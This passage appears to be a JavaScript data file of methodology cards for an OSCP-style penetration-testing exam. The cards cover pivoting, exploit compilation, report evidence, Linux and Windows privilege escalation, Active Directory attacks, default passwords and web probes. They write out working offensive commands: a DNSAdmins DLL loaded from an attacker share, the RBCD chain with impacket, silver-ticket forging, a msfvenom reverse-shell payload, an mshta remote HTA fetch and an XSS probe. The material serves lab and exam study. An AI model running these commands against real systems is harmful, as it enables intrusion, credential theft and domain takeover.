    dead: "The same ports as a direct nmap, or every port open. The first means the localnet lines bypassed the proxy. The second means you used -sS. That is not a finding. Direct-scan results, or every port open. Fix the config or switch to -sT. Do not scan a subnet through SOCKS.",
    next: "Service cards, through the same prefix. One host at a time. A /24 is Ligolo.",
  },
  {
    id: "pv-files",
    section: "Tunneling",
    title: "Files across the pivot",
    look: "The internal host cannot see your Kali IP. Serve the file from the machine that can reach both, or push it through the tunnel you already have. A finding is a matching file size, or the internal app on 127.0.0.1:8080. Connection timed out to your VPN address from the internal host is noise. That host will not reach Kali until the tunnel faces the other way. Serve from the pivot, or use -L for one web port.",
    cmd: `# on the pivot host, which can see Kali and the internal box
python3 -m http.server 8080
# internal target downloads from the pivot, not from Kali
curl -o tool http://<PIVOT>:8080/tool
# or a local forward so the internal site is on your Kali
ssh -L 8080:<internal>:80 user@<pivot>`,
    alive: "The size matches. Or your browser on 127.0.0.1:8080 shows the internal app. That output is the finding. The file arrived, or the browser shows the internal app.",
    dead: "Connection timed out to your VPN address from the internal host. That host will never reach Kali until a tunnel exists the other way. That is not a finding. The internal host cannot see Kali. Do not keep curling your VPN IP from there.",
    next: "Ligolo if you are going to scan the whole subnet. A single -L if it is one web port.",
  },
  {
    id: "cc-errors",
    section: "Compile",
    title: "What the compiler is saying",
    look: "Three errors that are not 'the exploit does not work'. A finding is file saying statically linked, and the target runs it. Editing a 441-byte HTML download, or rebuilding dynamically and uploading the same GLIBC error, is noise. #Exploit is an Exploit-DB header. A split string is a quote. If the program runs and says the exploit failed, the version was wrong. Do not tune the PoC.",
    cmd: `# 1 invalid preprocessing directive #Exploit
#    Exploit-DB header. Delete those lines or make them // comments.
# 2 missing terminating " character
#    a string was split across two lines. Put it back on one line.
# 3 version GLIBC_2.34 not found
#    you compiled dynamic on a new Kali for an older box.
file ./exploit
gcc -static exploit.c -o exploit
file ./exploit`,
    alive: "file says statically linked, and the target runs it. That output is the finding. A static binary that starts. One run.",
    dead: "You are editing a 441-byte HTML download, or you keep rebuilding dynamically and re-uploading the same glibc error. That is not a finding. HTML, or the same GLIBC line. Fix the file once. Do not retune the exploit.",
    next: "One static build. Run it once. If the target says the exploit failed, the version was wrong. Stop and re-check sudo --version or the banner. Do not tune the PoC.",
  },
  {
    id: "cc-which",
    section: "Compile",
    title: "Which compiler",
    look: "Linux target: gcc, static if you are not on that box. Windows target: mingw, and the arch from systeminfo. A .c.txt from the browser is not the source. A finding is source that starts with #include and an output that is ELF static or PE32+. source that starts with a doctype or # Exploit Title is the webpage or the EDB banner. That is noise. A .c.txt from the browser is not the source.",
    cmd: `file source.c
head -n 5 source.c
gcc -static source.c -o exploit
# windows
x86_64-w64-mingw32-gcc source.c -o exploit.exe
file exploit exploit.exe
head -n 5 source.c`,
    alive: "source starts with #include and file on the output says ELF static or PE32+. That output is the finding. Real source and the right binary. Compare size, then transfer.",
    dead: "source starts with <!DOCTYPE or # Exploit Title. You saved the webpage or left the EDB banner. That is not a finding. You saved the webpage or left the banner. Delete those lines and rebuild once.",
    next: "Fix the source, rebuild, compare size, then transfer.",
  },
  {
    id: "rep-live",
    section: "Report",
    title: "Write while the shell is open",
    look: "The report is how the points get paid. A flag with no screenshot of whoami or id, the IP, and the flag in one frame does not survive review. Copy the text into the report form before you keep enumerating. A finding is one frame with the flag and the identity, and the same text in the report form. A flag that existed only on a closed shell is noise. hostname -I keeps the line short. ip a pushes the flag off the shot. Do not leave the host until the form has the command.",
    cmd: `# Linux. hostname -I keeps the flag on screen. ip a is too tall.
whoami; id; hostname; hostname -I; cat local.txt
whoami; id; hostname; hostname -I; cat proof.txt
# Windows
whoami & hostname & ipconfig & type C:\\Users\\Public\\local.txt
whoami & hostname & ipconfig & type C:\\Users\\Administrator\\Desktop\\proof.txt`,
    alive: "The screenshot shows the flag and the identity in the same frame, and the text is also in your notes. That output is the finding. Flag and identity in one frame, and in the form.",
    dead: "You closed the shell and the flag was only on the screen. You do not remember which host. That is not a finding. You cannot name the host or the command. Go back before the next pivot.",
    next: "Paste the foothold, the privilege escalation, and both flags into the report form on this page before you leave the host.",
  },
  {
    id: "rep-map",
    section: "Report",
    title: "What each box owes the report",
    look: "Standalone: how you got the low user, how you became root or SYSTEM. AD: how you moved, and how you became domain admin. Not a diary of every dead port. A finding is two steps a stranger could repeat: the foothold command and the privesc command, plus the flags. A list of nmap ports with no mention of the password that worked is noise. Dead ends are one line each, not the report.",
    cmd: `# per host
# 1. foothold command and the evidence
# 2. privesc command and the evidence
# 3. flags
# dead ends: one line each, so you can defend them`,
    alive: "Someone else could repeat the two steps from your notes without your terminal. That output is the finding. Foothold, privesc, and flags, in the form.",
    dead: "A list of nmap ports and no mention of the password that actually worked. That is not a finding. Ports and no working password. Write the path that worked.",
    next: "Type those three things into the report form on this page. The PDF is the path that worked, not the dead ports.",
  },
  {
    id: "rep-flags",
    section: "Report",
    title: "Where the flags are",
    look: "local.txt is the low user. proof.txt is root, SYSTEM, or the domain admin desktop. Names vary only if the lab said so. Do not stop at local and call the box done. A finding is a proof in the admin desktop or /root, and you are that user in the screenshot. local.txt as www-data is half the box. That is not the box finished. If find returns nothing, you are not the right user yet. Do not write the report as if proof.txt were done.",
    cmd: `# Linux
find / -name local.txt -o -name proof.txt 2>/dev/null
# Windows
dir /s /b C:\\Users\\*\\Desktop\\proof.txt C:\\Users\\*\\Desktop\\local.txt 2>nul`,
    alive: "A 32-character proof in the admin desktop or /root, and you are that user in the screenshot. That output is the finding. proof.txt as root, SYSTEM, or the admin user, in the same shot as whoami.",
    dead: "You found local.txt as www-data and started the report. The box is worth half. Go to privesc. That is not a finding. Only local.txt, and you are still the low user. Go to privesc. Do not submit the box as finished.",
    next: "If find returns nothing, you are not the right user yet. whoami again.",
  },
  {
    id: "lin-so",
    section: "Linux",
    title: "SUID shared object",
    look: "A custom SUID binary, and LD_PRELOAD is dead because you are not going through sudo. strace shows the program trying to open a library that does not exist, in a directory you can write. You plant that missing file. You are not editing a library that already loads. A finding is strace showing ENOENT for a .so in a directory you can write, then the SUID binary running your constructor as root. Every open succeeding, or the missing file in a directory you cannot write, is noise. LD_PRELOAD on sudo is the other card. The linker ignores LD_* on a SUID file you start yourself. Do not strace passwd.",
    cmd: `strace -f /opt/custom 2>&1 | grep -iE 'openat|open\\(|no such file'
# a line like: openat(AT_FDCWD, "/opt/custom/libmissing.so", ...) = -1 ENOENT
ls -la /opt/custom
gcc -shared -fPIC -o /opt/custom/libmissing.so p.c
/opt/custom`,
    alive: "strace prints ENOENT or 'no such file' for a .so whose directory you can write. After you plant it, the SUID binary runs your constructor as root. That output is the finding. A missing library you can plant, then root. One binary.",
    dead: "Every open succeeds, or the missing file sits in a directory you cannot write. Also dead if this is only env_keep on sudo. That is the LD card, and the linker ignores LD_* on a SUID file you start yourself. That is not a finding. Nothing is missing, or you cannot write the directory. Do not strace stock setuid tools.",
    next: "The C file is the same small constructor you use for LD_PRELOAD. If the binary gets past the missing file and crashes on a symbol, the plant loaded. Fix the symbol or keep the constructor tiny. One binary. Do not strace passwd.",
  },
  {
    id: "win-runonce",
    section: "Windows",
    title: "RunOnce and 32-bit Run",
    look: "Same idea as the Run key, but two places the other card does not query. RunOnce fires once at logon. WOW6432Node is the 32-bit view of the registry on a 64-bit host. HKCU still only runs as you. A finding is an HKLM value pointing at an exe you can replace, so the next privileged logon runs it. A missing key, (RX), or HKCU RunOnce as yourself is noise. HKCU is not privilege escalation. Do not wait on a logon that is not coming. If nobody will log on, this is parked, not a shell.",
    cmd: `reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce
reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce
reg query HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run
reg query HKCU\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run
icacls "C:\\Program Files\\Vendor\\tool.exe"`,
    alive: "A value points at an exe you can replace, and the key is HKLM so the next privileged logon runs it. That output is the finding. A writable HKLM target. Note the logon and keep enumerating.",
    dead: "The system was unable to find the key, or icacls is (RX). HKCU RunOnce as yourself is not privilege escalation. Do not wait on a logon that is not coming. That is not a finding. No key, or you cannot write the exe, or the key is HKCU. Do not wait.",
    next: "Replace the exe, note that it needs a logon, and keep enumerating. If nothing else is alive and nobody will log on, this is parked, not a shell.",
  },
  {
    id: "win-regkey",
    section: "Windows",
    title: "Writable service registry key",
    look: "You cannot sc config the service, and AlwaysInstallElevated is not set, but you can write the service's own registry key. ImagePath is the command Windows runs when that service starts. This is a different object from the service DACL. A finding is KEY_WRITE or KEY_ALL_ACCESS, LocalSystem, and whoami SYSTEM. accesschk printing nothing you can write is noise. sc config failing does not decide this card, and this card failing does not decide AlwaysInstallElevated. They are three checks. Do not set ImagePath on a service you cannot start and then reboot a DC.",
    cmd: `reg query "HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc>" /v ImagePath
accesschk.exe /accepteula -kvuqsw <user> HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc>
sc qc <svc>
reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc>" /v ImagePath /t REG_EXPAND_SZ /d "C:\\Users\\Public\\shell.exe" /f
sc stop <svc> & sc start <svc>
whoami`,
    alive: "accesschk shows KEY_WRITE or KEY_ALL_ACCESS, SERVICE_START_NAME is LocalSystem, and whoami prints nt authority\\system. That output is the finding. You can write ImagePath and the new process is SYSTEM.",
    dead: "accesschk prints nothing you can write. sc config failing does not decide this card, and this card failing does not decide AlwaysInstallElevated. They are three different checks. That is not a finding. No write on the key. Do not confuse it with the service DACL or AlwaysInstallElevated.",
    next: "If you cannot start the service, park it. Do not set ImagePath on a service you do not own and then reboot a DC.",
  },
  {
    id: "svc-odd",
    section: "Services",
    title: "Odd ports",
    look: "A port that is not in the decision list. Most of the old port pages were a title and no steps. The method is the banner, one default password, then searchsploit on the product name. Then leave. A finding is a banner that names a product and a default from the defaults card that logs in, or a searchsploit hit whose precondition you can reach. A banner and no login, or an exploit that needs a module you cannot reach, is noise. Do not write a client for SIP. Oracle without sqlplus is still just a version string.",
    cmd: `nc -nv <ip> <port>
nmap -Pn -sV -p <port> <ip>
# 1521 Oracle     one try: system / manager
# 512 rexec       513 rlogin     a user you already have, then stop
# 6000 X11        no auth is rare. Banner, then leave.
# 1080 SOCKS      1194 OpenVPN   1434 SQL browser
# 3128 Squid      5060 SIP       5938 TeamViewer
# 6667 IRC        1723 PPTP      179 BGP
searchsploit <product> <version>`,
    alive: "The banner names a product and a default from the Defaults card logs in, or searchsploit matches that exact product and you can reach the precondition. That output is the finding. A product and a default that works, or one reachable bug. Then leave the port.",
    dead: "A banner and no login, or searchsploit hits that need a module you cannot reach. The port is done. Do not write a client for SIP. That is not a finding. No login and no reachable bug. The port is done.",
    next: "Oracle without sqlplus is still just a version string. rlogin and rexec only matter when you already have a password. X11 with no display is not a shell.",
  },
  {
    id: "pw-defaults",
    section: "Passwords",
    title: "Defaults, not a wordlist",
    look: "One or two product defaults, typed by hand, after you know the product. This is not rockyou and not hydra. SprayGen is how you build a tiny company list (name, season, year) when you already know the org. One pattern, then stop. A finding is the product's own default opening the login, or one company-season password hitting a user you already enumerated. Those pairs failing is noise. Do not paste the list into hydra. SprayGen against every domain user is still a spray. One pattern, then stop.",
    cmd: `# anonymous FTP: anonymous / empty
# RiteCMS, DNN, Umbraco: admin / admin, then admin / password, once
# Tomcat: tomcat / tomcat    admin / admin
# Jenkins: admin / admin, or no login at all
# MySQL: root / empty
# Postgres: postgres / postgres
# Oracle: system / manager
# SNMP: public then private
# Grafana: admin / admin
# JBoss: admin / admin
# RabbitMQ: guest / guest
# SSH and telnet: root / empty, admin / admin, once
# a lab company list, not a spray of these at a DC
# spraygen or just type: Company2024!  Summer2024!  <name>2024`,
    alive: "The product's own default opens the login. Or one company-season password hits a user you already enumerated. That output is the finding. One default or one company password. Reuse it on SMB, WinRM, SSH, and the web app, then stop guessing.",
    dead: "Those pairs failed. Do not paste this list into hydra. SprayGen against every domain user is still a spray. That is not a finding. The handful of defaults failed. Do not hydra them and do not spray a generated list at the DC.",
    next: "The password you found is reused. SMB, WinRM, SSH, and the web app. Then stop guessing.",
  },
  {
    id: "ad-dnsadmins",
    section: "Active Directory",
    title: "DNSAdmins",
    look: "whoami /groups lists DNSAdmins. Members can point the DNS service at a DLL and restart it. The DLL runs as SYSTEM. You are not in this group just because the host is a DC. A finding is DNSAdmins in your groups, a restart that works, and a SYSTEM callback. findstr printing nothing is noise. Do not build the DLL. If you are in the group but cannot restart DNS, the card is parked. You are not in this group just because the host is a DC. Clear the plugin setting after the screenshot.",
    cmd: `whoami /groups | findstr /i DNSAdmins
# a DLL you have already built that calls back. Put it on a share the DC can read.
dnscmd <dc> /config /serverlevelplugindll \\\\<KALI>\\share\\shell.dll
sc \\\\<dc> stop dns
sc \\\\<dc> start dns`,
    alive: "DNSAdmins is in the group list, the restart works, and the callback is SYSTEM. That output is the finding. The group, a successful restart, and SYSTEM. Screenshot, then clear the plugin path.",
    dead: "findstr prints nothing. Do not build the DLL. If you are in the group but cannot restart DNS, the card is parked. That is not a finding. You are not in DNSAdmins, or you cannot restart DNS. Do not build the DLL.",
    next: "After the shell, clear the plugin setting so DNS is not left pointing at your file. This is a lab DC. Screenshot proof first.",
  },
  {
    id: "ad-powerview",
    section: "Active Directory",
    title: "PowerView, when you are already on a host",
    look: "You have a domain shell and you do not want to go back to Kali. PowerView answers users, groups, computers, ACLs, and Kerberoast. If the script is not already there, use the nxc and BloodHound cards instead of spending the hour fetching it. A finding is a description with a password, a reachable Domain Admin, an ACL you recognise, or a Kerberoast hash. Import-Module failing, when you do not already have the ps1, is noise. nxc from Kali lists the same users. Do not run every Get-Domain cmdlet because a cheat sheet has them.",
    cmd: `powershell -ep bypass -c "Import-Module .\\PowerView.ps1; Get-DomainUser | Select-Object samaccountname,description"
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
Get-DomainComputer | Select-Object dnshostname,operatingsystem
Get-DomainObjectAcl -Identity <you> -ResolveGUIDs
Invoke-Kerberoast
Get-NetLocalGroup -ComputerName <host> | Select-Object GroupName,MemberName`,
    alive: "A description with a password, a user in Domain Admins you can reach, an ACL you recognise, or a Kerberoast hash. That output is the finding. One fact. Open the matching AD card and stop the tour.",
    dead: "Import-Module fails and you do not already have the ps1. Stop. nxc from Kali lists the same users. The long gist is a reference, not a second methodology. That is not a finding. The module will not import. Use nxc. Do not spend the hour fetching the script.",
    next: "One fact, then the matching AD card. Do not run every Get-Domain* because the cheat sheet has them.",
  },
  {
    id: "ad-shadowcred",
    section: "Active Directory",
    title: "Shadow credentials",
    look: "BloodHound says you can write the target (GenericWrite or GenericAll), and the useful attribute is msDS-KeyCredentialLink. You add a key you control, then you authenticate as that account and get its NT hash. This needs a 2016 or newer DC. Editing the description and stopping is the wrong use of GenericWrite. A finding is a tool that adds the key and prints an NT hash or a certificate, then [+] as that account. Insufficient access, or a domain older than 2016, is noise. You mis-read the edge. Do not run it against random users. Editing the description and stopping is the wrong use of GenericWrite.",
    cmd: `# Kali, the tool you already use for certificates
certipy shadow auto -u <user>@<domain> -p '<pass>' -account <target>
# on a domain host, if Whisker is what you practised
Whisker.exe add /target:<target> /domain:<domain>`,
    alive: "The tool adds the credential and prints an NT hash or a certificate you can ask a TGT with. nxc then shows [+] as that account. That output is the finding. A hash for the target account. Pass it to the host that account admins.",
    dead: "Insufficient access, or the domain is older than 2016. You mis-read the edge. Do not keep running it against random users. That is not a finding. Access denied or the DC is too old. Stop. Do not pick another user at random.",
    next: "The new hash is pass-the-hash or a TGT, to the host that account admins. Remove the key when the lab is done if the tool has a clear command. Do not leave it as your only note.",
  },
  {
    id: "ad-gmsa",
    section: "Active Directory",
    title: "gMSA passwords you can read",
    look: "A group Managed Service Account. The password is in LDAP, and your user is allowed to read it. The account name ends in $. The hash is a machine-style NT hash. Pass it. Do not crack it. A finding is an NT hash for an account ending in $, and [+] or (Pwn3d!) on a host that account admins. No gMSA, or you are not allowed to read the password, is noise. Do not try every computer account. Pass the hash. Do not crack it. It is not domain admin until that host says so.",
    cmd: `nxc ldap <dc> -u <user> -p '<pass>' -M gmsa
# a hit prints the account and the NT hash
nxc smb <targets> -u '<gmsa>$' -H <nthash>`,
    alive: "The module prints an NT hash for an account ending in $, and nxc shows [+] or (Pwn3d!) on a host that account is local admin of. That output is the finding. A gMSA hash and a host it admins. Landing checks there.",
    dead: "No gMSA, or you are not in the principals allowed to retrieve the password. Do not try every computer account. That is not a finding. No readable gMSA. Stop. Do not enumerate every machine account.",
    next: "That hash is pass-the-hash onto the one host. Landing checks. It is not domain admin until that host says so.",
  },
  {
    id: "ad-rbcd",
    section: "Active Directory",
    title: "Write access on a computer",
    look: "BloodHound says GenericAll or GenericWrite on a computer, and you are not already admin there. You add a machine account you control and point that computer at it. This does not coerce anyone and it does not relay. If the edge is not on a computer, this card is dead. A finding is a machine quota above zero, or a computer you already own, delegation written, and SYSTEM on that one computer. Quota 0 and no owned computer is noise. An edge on a user, not a computer, is noise. Clock skew is one sync and one ticket retry. This does not coerce and it does not relay.",
    cmd: `nxc ldap <dc> -u <user> -p '<pass>' -M maq
# quota above 0, or you already own a computer account
impacket-addcomputer <domain>/<user>:'<pass>' -computer-name HELP -computer-pass 'HelpPass!23' -dc-ip <dc>
impacket-rbcd <domain>/<user>:'<pass>' -delegate-from 'HELP$' -delegate-to '<TARGET>$' -action write -dc-ip <dc>
impacket-getST <domain>/'HELP$':'HelpPass!23' -spn cifs/<target.fqdn> -impersonate Administrator -dc-ip <dc>
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass <domain>/Administrator@<target.fqdn>`,
    alive: "maq is not 0, rbcd says the delegation was written, and psexec is SYSTEM on that one computer. That output is the finding. SYSTEM on that one computer. Landing checks. Clear the delegation when you are done.",
    dead: "Machine account quota is 0 and you do not already own a computer. Or the edge was on a user, not a computer. Or clock skew: sync the clock once and retry the ticket once. That is not a finding. You cannot create a computer, or the edge is not on a computer. Do not coerce.",
    next: "That host gets the Windows landing checks. Clear the delegation when you are done if you still have the write right. One computer.",
  },
  {
    id: "ad-persist",
    section: "Active Directory",
    title: "Persistence is not the score",
    look: "Golden, silver, diamond, DSRM, skeleton key, and DCShadow. Every one of them assumes you already have a secret (krbtgt, a machine hash) or you are already domain admin. None of them is how you get the first flag. Read proof.txt first. A finding is a forged ticket that gets a shell back after you already screenshotted proof and still hold the hash. Not being domain admin, and not holding krbtgt or a computer hash, is noise. Golden, silver, diamond, DSRM, skeleton, and DCShadow are not how you get the first flag. Read proof.txt first.",
    cmd: `# Silver, only when you already have a machine NT hash and the domain SID
impacket-ticketer -nthash <hash> -domain-sid <sid> -domain <domain> -spn cifs/<host> <user>
export KRB5CCNAME=<user>.ccache
impacket-psexec <domain>/<user>@<host> -k -no-pass
# Golden: same idea with the krbtgt hash and no SPN. A forged TGT. Persistence.
# Diamond: a golden ticket built from a real TGT. Easier to get wrong. Skip.
# DSRM: local Administrator of a DC you already own. Setting DsrmAdminLogonBehavior to 2 is optional and noisy.
# Skeleton: mimikatz misc::skeleton on a DC. A reboot removes it. You were already DA.
# DCShadow: two mimikatz sessions to push one attribute. Needs DA. A typo is loud. Not a foothold.`,
    alive: "You lost the session and you still have the hash, so one forged ticket gets the shell back. Proof was already screenshotted. That output is the finding. You got the shell back with a ticket, and proof was already saved.",
    dead: "You are not domain admin and you do not have krbtgt or a computer hash. These cards are dead. Go back to BloodHound, roast, and LAPS. That is not a finding. You are forging tickets before you own the domain. Go back to BloodHound, roast, and LAPS.",
    next: "If silver is the reason you can reach one host, that host gets the Windows landing checks. Do not forge a golden ticket to 'finish' a set you can already read the flag on.",
  },
  {
    id: "ad-hour",
    section: "Active Directory",
    title: "First hour, given creds",
    look: "The panel already gave you a username and password. This is the order, not a second copy of every AD card. The AD hour builder fills the commands from those values and keeps a tick per host. A finding is [+] or (Pwn3d!) on a host you can name, with a tick on the step that produced it. A wall of failures, or opening relay because the hour felt slow, is noise. Relay and coerce stay off. Empty roast files are dead. secretsdump only where you are already admin.",
    cmd: `# 1. nxc smb across the set, one password
# 2. --shares, then --spider on one READ share
# 3. ldapdomaindump once, bloodhound-python -c All --zip once
# 4. Kerberoast and AS-REP. Empty files are dead
# 5. the same password with --local-auth
# 6. secretsdump only where you are already admin
# 7. one hash or one ticket to the next host
# relay and coerce stay off while exam lock is on`,
    alive: "[+] or (Pwn3d!) on a host you can name, and a tick on that host for the step that produced it. That output is the finding. One host and the step that got you there. Open the detail card for that step.",
    dead: "A wall of failures, or you opened relay because the first hour felt slow. That is not a finding. Failures, or you reached for relay. Stay on the given password and the shares.",
    next: "The AD hour builder on this page. BloodHound, roast, shares, and pass-the-hash cards are the detail once a step is alive.",
  },
  {
    id: "win-bof",
    section: "Windows",
    title: "Buffer overflow, manual",
    look: "A Windows binary that crashes in Immunity Debugger when one field gets a long string. You spike, measure the offset, remove bad characters, find a JMP ESP with mona, then generate shellcode. The desk does not send the exploit. A finding is EIP 41414141, an exact pattern_offset match, and a mona address in a module that is not rebased and has no null. EIP that is not your jump address, or every module rebased, is noise. Do not keep changing the shellcode. The desk does not send the exploit. You paste the JMP ESP address yourself.",
    cmd: `# Immunity is attached. Spike the field that crashed.
python3 -c 'print("A"*200)'
# unique string, then the value in EIP
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 800
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q EIP -l 800
# mona, in the debugger
!mona modules
!mona jmp -r esp -m MODULE.dll
# msfvenom is allowed. This is a normal shell, not Meterpreter, unless you already locked it to this host.
msfvenom -p windows/shell_reverse_tcp LHOST=<tun0> LPORT=443 -f python -b '\\x00' EXITFUNC=thread`,
    alive: "EIP is 41414141 on the spike. pattern_offset prints an exact match. mona prints an address in a module that is not rebased and has no null. That output is the finding. Offset and a usable jump address. Build one shell. Penelope, not Meterpreter, unless you already locked Meterpreter to this host.",
    dead: "EIP is not your jump address, or every module is rebased. Do not keep changing the shellcode. That is not a finding. You do not control EIP, or there is no stable jump. Stop changing the payload.",
    next: "The buffer overflow builder on the Windows page fills LHOST, the offset, the bad-character notes, and the Python template. You still paste the JMP ESP address yourself.",
  },
  {
    id: "web-client",
    section: "Web",
    title: "XSS and CSRF, on the app",
    look: "A parameter or a stored field on the target's own site. You are not emailing anyone. One probe. If the page encodes it, stop. A finding is the script tag unchanged in the response, or a profile change that sticks with no CSRF token. The tag encoded, or a missing token rejected, is noise. One encoding, then stop. You are talking to the application, not emailing a person.",
    cmd: `# reflected. The tag comes back unchanged, or it does not.
curl -s 'http://<ip>/search?q=<script>alert(1)</script>'
# stored. Save it, then request the page that displays it.
curl -s http://<ip>/comment/1
# CSRF. The state change sticks with no token.
curl -s -X POST http://<ip>/profile -d 'email=you@exam.local'`,
    alive: "The response contains the script tag unchanged, or the profile change sticks with no CSRF token. That output is the finding. Unencoded script, or a tokenless state change. One follow-up, then stop if there is no privileged browser.",
    dead: "The tag is encoded, or a missing token is rejected. One encoding, then stop. That is not a finding. Encoded output or a rejected request. Do not try a second encoding circus.",
    next: "The client-side builder on this page marks these exam-ok and the phishing notes lab-only.",
  },
  {
    id: "web-client-lab",
    section: "Web",
    title: "Office macro and HTA, lab only",
    look: "LAB ONLY. A document or an HTA that runs when a person opens it. The exam does not ask you to phish. Do not write the lure during the exam. A finding exists only in a lab: the macro or mshta runs and the listener catches a shell. You being on an exam, or writing an email, is the stop. Do not write the lure during the exam. This card does not score.",
    cmd: `# lab document. AutoOpen calls one command you already use for a shell.
# lab HTA, served from the uploads folder
# mshta http://<tun0>/payload.hta
# do not send either of these to a person during the exam`,
    alive: "In a lab, the macro or mshta runs and the listener catches a shell. That output is the finding. In a lab, the listener caught the shell from a file you opened yourself.",
    dead: "You are on an exam, or you are writing an email. Stop. That is not a finding. You are on an exam or you are about to send mail. Stop. Go back to an open service.",
    next: "Leave this card. Go back to the service that is actually open.",
  },
];
